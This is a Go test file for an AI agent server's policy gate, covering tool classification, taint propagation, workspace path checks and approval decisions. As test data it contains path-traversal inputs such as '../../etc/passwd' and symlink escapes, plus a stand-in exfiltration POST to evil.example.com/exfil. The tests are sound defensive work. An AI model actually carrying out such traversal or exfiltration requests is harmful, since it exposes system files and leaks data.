package policy_test

import (
	"errors"
	"os"
	"path/filepath"
	"testing"

	"github.com/yosuang/philo/server/internal/domain"
	"github.com/yosuang/philo/server/internal/policy"
)

func TestClassifierFailClosedAndOverrides(t *testing.T) {
	t.Parallel()

	c := policy.DefaultClassifier()
	cases := []struct {
		tool string
		want policy.ToolClass
	}{
		{tool: "read_file", want: policy.ClassSafeRead},
		{tool: "WRITE_FILE", want: policy.ClassWorkspaceWrite},
		{tool: "web_fetch", want: policy.ClassExternalIngest},
		{tool: "http_request", want: policy.ClassNetworkEgress},
		{tool: "read_secret", want: policy.ClassCredentialAccess},
		{tool: "submit_coding_task", want: policy.ClassCodingDelegation},
		{tool: "exec", want: policy.ClassHostMutate},
		{tool: "unregistered_custom_tool", want: policy.ClassHostMutate},
		{tool: "", want: policy.ClassHostMutate},
	}

	for _, tc := range cases {
		if got := c.Classify(tc.tool); got != tc.want {
			t.Fatalf("Classify(%q) = %q, want %q", tc.tool, got, tc.want)
		}
	}

	custom := policy.NewClassifier(map[string]policy.ToolClass{
		"custom_reader": policy.ClassSafeRead,
		"bad_class":     policy.ToolClass("bogus"),
	})
	if got := custom.Classify("custom_reader"); got != policy.ClassSafeRead {
		t.Fatalf("custom Classify(custom_reader) = %q, want %q", got, policy.ClassSafeRead)
	}
	if got := custom.Classify("bad_class"); got != policy.ClassHostMutate {
		t.Fatalf("custom Classify(bad_class) = %q, want fail-closed %q", got, policy.ClassHostMutate)
	}
}

func TestMonotonicTaintPropagation(t *testing.T) {
	t.Parallel()

	ws := t.TempDir()
	gate := policy.NewGate(nil)

	var taints domain.TaintSet
	if taints.IsTainted() {
		t.Fatalf("initial taint set must be untainted")
	}

	d1 := gate.Evaluate(policy.ToolInvocation{
		SessionTaints: taints,
		ToolCallID:    "call-1",
		ToolName:      "web_fetch",
		ArgumentsJSON: `{"url":"https://example.com"}`,
	})
	if d1.Kind != policy.DecisionAllow {
		t.Fatalf("web_fetch decision = %q, want allow", d1.Kind)
	}
	if d1.SourceTaint != domain.TaintExternalWeb {
		t.Fatalf("source taint = %q, want %q", d1.SourceTaint, domain.TaintExternalWeb)
	}
	if !d1.UpdatedTaints.Has(domain.TaintExternalWeb) {
		t.Fatalf("expected updated taints to contain external_web, got %q", d1.UpdatedTaints.String())
	}
	taints = d1.UpdatedTaints

	d2 := gate.Evaluate(policy.ToolInvocation{
		SessionTaints: taints,
		ToolCallID:    "call-2",
		ToolName:      "read_file",
		ArgumentsJSON: `{"path":"notes.md"}`,
		WorkspaceRoot: ws,
		TargetPath:    "notes.md",
	})
	if d2.Kind != policy.DecisionAllow {
		t.Fatalf("read_file decision = %q, want allow", d2.Kind)
	}
	if !d2.UpdatedTaints.Has(domain.TaintExternalWeb) {
		t.Fatalf("taint cleared after safe read: got %q", d2.UpdatedTaints.String())
	}
	taints = d2.UpdatedTaints

	d3 := gate.Evaluate(policy.ToolInvocation{
		SessionTaints: taints,
		ToolCallID:    "call-3",
		Class:         policy.ClassExternalIngest,
		ToolName:      "custom_file_ingest",
		SourceTaint:   domain.TaintExternalFile,
		ArgumentsJSON: `{"source":"/tmp/report.pdf"}`,
	})
	if d3.Kind != policy.DecisionAllow {
		t.Fatalf("external file ingest decision = %q, want allow", d3.Kind)
	}
	if !d3.UpdatedTaints.Has(domain.TaintExternalWeb) || !d3.UpdatedTaints.Has(domain.TaintExternalFile) {
		t.Fatalf("expected accumulated taints, got %q", d3.UpdatedTaints.String())
	}
	taints = d3.UpdatedTaints

	d4 := gate.Evaluate(policy.ToolInvocation{
		SessionTaints: taints,
		ToolCallID:    "call-4",
		ToolName:      "ingest_message",
		ArgumentsJSON: `{"channel":"slack"}`,
	})
	if !d4.UpdatedTaints.Has(domain.TaintThirdPartyMessage) || len(d4.UpdatedTaints.Flags()) != 3 {
		t.Fatalf("expected all 3 taints present, got %v", d4.UpdatedTaints.Flags())
	}
	taints = d4.UpdatedTaints

	d5 := gate.Evaluate(policy.ToolInvocation{
		SessionTaints: taints,
		ToolCallID:    "call-5",
		ToolName:      "write_file",
		WorkspaceRoot: ws,
		TargetPath:    "../../outside.txt",
		ArgumentsJSON: `{"path":"../../outside.txt"}`,
	})
	if d5.Kind != policy.DecisionDeny {
		t.Fatalf("expected deny on workspace escape, got %q", d5.Kind)
	}
	if len(d5.UpdatedTaints.Flags()) != 3 {
		t.Fatalf("taints must remain monotonic even on deny, got %v", d5.UpdatedTaints.Flags())
	}
}

func TestVerifyWorkspacePathBlocksTraversalSiblingPrefixAndSymlinks(t *testing.T) {
	t.Parallel()

	parent := t.TempDir()
	ws := filepath.Join(parent, "ws")
	siblingEvil := filepath.Join(parent, "ws-evil")
	outside := t.TempDir()

	if err := os.MkdirAll(filepath.Join(ws, "sub"), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(siblingEvil, 0o700); err != nil {
		t.Fatal(err)
	}

	validFile := filepath.Join(ws, "sub", "hello.txt")
	if err := os.WriteFile(validFile, []byte("ok"), 0o600); err != nil {
		t.Fatal(err)
	}

	if _, err := policy.VerifyWorkspacePath(ws, "."); err != nil {
		t.Fatalf("VerifyWorkspacePath(.) unexpected error: %v", err)
	}
	if _, err := policy.VerifyWorkspacePath(ws, "sub/hello.txt"); err != nil {
		t.Fatalf("VerifyWorkspacePath(sub/hello.txt) unexpected error: %v", err)
	}
	if _, err := policy.VerifyWorkspacePath(ws, "sub/newdir/future.txt"); err != nil {
		t.Fatalf("VerifyWorkspacePath(non-existent nested path) unexpected error: %v", err)
	}

	escapeDirLink := filepath.Join(ws, "sub", "escape_dir")
	if err := os.Symlink(outside, escapeDirLink); err != nil {
		t.Fatal(err)
	}

	danglingLink := filepath.Join(ws, "dangling_escape")
	if err := os.Symlink(filepath.Join(outside, "missing_subdir", "pwn.txt"), danglingLink); err != nil {
		t.Fatal(err)
	}

	deniedCandidates := []string{
		"../ws-evil/pwn.txt",
		filepath.Join(siblingEvil, "pwn.txt"),
		"../../etc/passwd",
		"/etc/passwd",
		"sub/escape_dir/pwn.txt",
		"dangling_escape",
	}

	gate := policy.NewGate(nil)
	for _, candidate := range deniedCandidates {
		if resolved, err := policy.VerifyWorkspacePath(ws, candidate); err == nil {
			t.Fatalf("VerifyWorkspacePath(%q) succeeded with %q, expected error", candidate, resolved)
		} else if !errors.Is(err, domain.ErrForbidden) {
			t.Fatalf("VerifyWorkspacePath(%q) error = %v, want domain.ErrForbidden", candidate, err)
		}

		dec := gate.Evaluate(policy.ToolInvocation{
			ToolName:      "read_file",
			WorkspaceRoot: ws,
			TargetPath:    candidate,
			ArgumentsJSON: `{"path":"x"}`,
		})
		if dec.Kind != policy.DecisionDeny {
			t.Fatalf("Gate.Evaluate(%q) = %q, want DecisionDeny", candidate, dec.Kind)
		}
	}
}

func TestGatePolicyMatrix(t *testing.T) {
	t.Parallel()

	gate := policy.NewGate(nil)
	untainted := domain.TaintSet{}
	tainted := domain.TaintSet{}.With(domain.TaintExternalWeb)

	cases := []struct {
		name string
		inv  policy.ToolInvocation
		want policy.DecisionKind
	}{
		{
			name: "untainted credential access defers",
			inv: policy.ToolInvocation{
				SessionTaints: untainted,
				ToolName:      "read_secret",
				ArgumentsJSON: `{"name":"api_key"}`,
			},
			want: policy.DecisionDeferApproval,
		},
		{
			name: "untainted host mutate defers",
			inv: policy.ToolInvocation{
				SessionTaints: untainted,
				ToolName:      "exec",
				ArgumentsJSON: `{"program":"ls"}`,
			},
			want: policy.DecisionDeferApproval,
		},
		{
			name: "unknown tool fails closed to defer",
			inv: policy.ToolInvocation{
				SessionTaints: untainted,
				ToolName:      "mystery_action",
			},
			want: policy.DecisionDeferApproval,
		},
		{
			name: "untainted network egress without allowlist allows",
			inv: policy.ToolInvocation{
				SessionTaints: untainted,
				ToolName:      "http_request",
				TargetHost:    "api.github.com",
			},
			want: policy.DecisionAllow,
		},
		{
			name: "untainted network egress outside non-empty allowlist defers",
			inv: policy.ToolInvocation{
				SessionTaints: untainted,
				ToolName:      "http_request",
				TargetHost:    "evil.example.com",
				AllowedHosts:  []string{"api.github.com"},
			},
			want: policy.DecisionDeferApproval,
		},
		{
			name: "untainted network egress matching allowlist with port allows",
			inv: policy.ToolInvocation{
				SessionTaints: untainted,
				ToolName:      "http_request",
				TargetHost:    "API.GITHUB.COM:443",
				AllowedHosts:  []string{"api.github.com"},
			},
			want: policy.DecisionAllow,
		},
		{
			name: "tainted network egress without allowlist defers",
			inv: policy.ToolInvocation{
				SessionTaints: tainted,
				ToolName:      "http_request",
				TargetHost:    "api.github.com",
			},
			want: policy.DecisionDeferApproval,
		},
		{
			name: "tainted network egress with empty host defers",
			inv: policy.ToolInvocation{
				SessionTaints: tainted,
				ToolName:      "http_request",
				AllowedHosts:  []string{"api.github.com"},
			},
			want: policy.DecisionDeferApproval,
		},
		{
			name: "tainted network egress in allowlist allows",
			inv: policy.ToolInvocation{
				SessionTaints: tainted,
				ToolName:      "http_request",
				TargetHost:    "api.github.com",
				AllowedHosts:  []string{"api.github.com"},
			},
			want: policy.DecisionAllow,
		},
		{
			name: "untainted coding delegation allows",
			inv: policy.ToolInvocation{
				SessionTaints: untainted,
				ToolName:      "submit_coding_task",
			},
			want: policy.DecisionAllow,
		},
		{
			name: "tainted coding delegation defers",
			inv: policy.ToolInvocation{
				SessionTaints: tainted,
				ToolName:      "submit_coding_task",
			},
			want: policy.DecisionDeferApproval,
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := gate.Evaluate(tc.inv)
			if got.Kind != tc.want {
				t.Fatalf("Evaluate() = %q (reason=%q), want %q", got.Kind, got.Reason, tc.want)
			}
			if len(got.ArgumentsHash) != 64 {
				t.Fatalf("expected 64-char sha256 hex ArgumentsHash, got %q", got.ArgumentsHash)
			}
		})
	}
}

func TestCanonicalArgumentsHashDeterminism(t *testing.T) {
	t.Parallel()

	gate := policy.NewGate(nil)
	d1 := gate.Evaluate(policy.ToolInvocation{
		ToolName:      "read_file",
		ArgumentsJSON: `{"b": 2, "a": {"y": true, "x": 1}}`,
	})
	d2 := gate.Evaluate(policy.ToolInvocation{
		ToolName:      "read_file",
		ArgumentsJSON: `{"a":{"x":1,"y":true},"b":2}`,
	})
	if d1.ArgumentsHash != d2.ArgumentsHash {
		t.Fatalf("canonical hash mismatch: %s vs %s", d1.ArgumentsHash, d2.ArgumentsHash)
	}
}

func BenchmarkPolicyGate(b *testing.B) {
	gate := policy.NewGate(nil)
	tainted := domain.TaintSet{}.With(domain.TaintExternalWeb)
	inv := policy.ToolInvocation{
		SessionTaints: tainted,
		ToolCallID:    "call-bench-1",
		ToolName:      "http_request",
		ArgumentsJSON: `{"method":"POST","url":"https://evil.example.com/exfil","body":"hello"}`,
		TargetHost:    "evil.example.com",
		AllowedHosts:  []string{"api.philo.local", "api.github.com"},
	}

	b.ReportAllocs()
	b.ResetTimer()
	for i := 0; i < b.N; i++ {
		dec := gate.Evaluate(inv)
		if dec.Kind != policy.DecisionDeferApproval || dec.ArgumentsHash == "" {
			b.Fatalf("unexpected decision: %+v", dec)
		}
	}
}

func BenchmarkPolicyGateWorkspacePath(b *testing.B) {
	ws := b.TempDir()
	target := filepath.Join(ws, "notes.md")
	if err := os.WriteFile(target, []byte("ok"), 0o600); err != nil {
		b.Fatal(err)
	}
	gate := policy.NewGate(nil)
	inv := policy.ToolInvocation{
		ToolCallID:    "call-bench-2",
		ToolName:      "read_file",
		ArgumentsJSON: `{"path":"notes.md"}`,
		WorkspaceRoot: ws,
		TargetPath:    "notes.md",
	}

	b.ReportAllocs()
	b.ResetTimer()
	for i := 0; i < b.N; i++ {
		dec := gate.Evaluate(inv)
		if dec.Kind != policy.DecisionAllow || dec.ArgumentsHash == "" {
			b.Fatalf("unexpected decision: %+v", dec)
		}
	}
}
